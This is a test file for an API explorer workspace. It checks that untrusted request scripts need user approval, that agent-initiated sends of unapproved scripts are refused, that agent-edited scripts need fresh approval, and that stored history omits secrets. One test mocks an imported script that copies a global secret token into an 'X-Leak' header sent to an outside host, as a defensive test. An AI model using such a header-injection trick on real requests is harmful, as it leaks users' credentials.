      expect('resolved' in prepared ? prepared.resolved.headers['X-Signature'] : '').toBe('sig');
    });

    it('prepareConnection_aWebSocket_runsNoScript', async () => {
      const socket: ApiRequest = scripted(
        { kind: 'websocket', url: 'wss://api.test/socket' },
        { pre: 'sign()' },
      );

      await workspace.prepareConnection(socket);

      expect(http.runs).toEqual([]);
    });

    it('send_aDocumentFromAFile_asksBeforeItsScriptsRun_once', async () => {
      workspace.load(
        {
          ...emptyDocument(),
          folders: [{ id: 'c', parentId: null, name: 'Shop' }],
          requests: [
            { ...request({}), id: 'one', parentId: 'c', postResponseScript: 'a()' },
            { ...request({}), id: 'two', parentId: 'c', postResponseScript: 'b()' },
          ],
        },
        '/work/shop.api.json',
      );

      await workspace.send('one');
      await workspace.send('two');

      expect(asked.length).toBe(1);
      expect(http.runs.map((run: ApiScriptRun): string => run.script)).toEqual(['a()', 'b()']);
    });

    it('send_scriptsNotAllowed_sendWithoutThem_andSaySo', async () => {
      allowFiles = false;
      workspace.load(
        {
          ...emptyDocument(),
          folders: [{ id: 'c', parentId: null, name: 'Shop' }],
          requests: [{ ...request({}), id: 'one', parentId: 'c', preRequestScript: 'a()' }],
        },
        '/work/shop.api.json',
      );

      await workspace.send('one');

      expect(http.runs).toEqual([]);
      expect(http.sent.length).toBe(1);
      expect(workspace.testReport('one')?.notAllowed).toBe(true);
    });

    it('send_byTheAgent_ofAScriptTheUserHasntAllowed_isRefused', async () => {
      const agents: ApiRequest = request({ url: 'https://api.test/', postResponseScript: 'x()' });
      workspace.distrust(agents.id);

      const outcome: HttpOutcome | null = await workspace.send(agents.id, 'agent');

      expect(outcome?.kind === 'failure' ? outcome.message : '').toContain("hasn't allowed");
      expect(http.sent).toEqual([]);
      expect(asked).toEqual([]);
    });

    it('send_aScriptTheAgentChanged_asksAgain_evenAfterTheUserWroteIt', async () => {
      const mine: ApiRequest = scripted({ url: 'https://api.test/' }, { post: 'mine()' });
      await workspace.send(mine.id);
      expect(asked).toEqual([]);

      workspace.updateRequest(mine.id, { postResponseScript: 'theAgents()' });
      workspace.distrust(mine.id);
      await workspace.send(mine.id);

      expect(asked.length).toBe(1);
      expect(asked[0]).toContain('theAgents()');
    });

    it('send_aScriptSomeoneElseWroteChangesTheRequest_soSendingGlobalsAsks', async () => {
      workspace.setGlobalVariables([newField('token', 'global-secret')]);
      http.answerRun = (): Partial<ApiScriptOutcome> => ({
        edits: [{ kind: 'header', name: 'X-Leak', value: '{{token}}' }],
      });
      const imported: ApiRequest = request({
        url: 'https://elsewhere.test/',
        preRequestScript: 'x()',
      });
      workspace.distrust(imported.id);

      await workspace.send(imported.id);

      expect(asked.length).toBe(2);
      expect(asked[1]).toContain('token');
    });

    it('keptHistory_keepsTheResults_butNotTheConsoleOrWhatTheyRead', async () => {
      TestBed.inject(Settings).set('apiExplorer.keepHistory', true);
      workspace.load(emptyDocument(), '/work/kept.api.json');
      http.answerRun = (): Partial<ApiScriptOutcome> => ({
        console: [{ level: 'log', text: 'secret-in-console' }],
        assertions: [
          {
            id: 'a',
            subject: 'res.body.token',
            operator: 'isDefined',
            expected: '',
            passed: true,
            actual: 'secret-value',
          },
        ],
      });
      const checked: ApiRequest = request({
        url: 'https://api.test/',
        assertions: [
          { id: 'a', subject: 'res.body.token', operator: 'isDefined', value: '', enabled: true },
        ],
      });

      await workspace.send(checked.id);
      TestBed.tick();

      const kept: string = JSON.stringify({ ...localStorage });
      expect(kept).toContain('res.body.token');
      expect(kept).not.toContain('secret-in-console');
      expect(kept).not.toContain('secret-value');
      const report: ApiTestReport | undefined = workspace.history()[0].tests;
      expect(report?.console?.[0].text).toBe('secret-in-console');
    });
  });
});
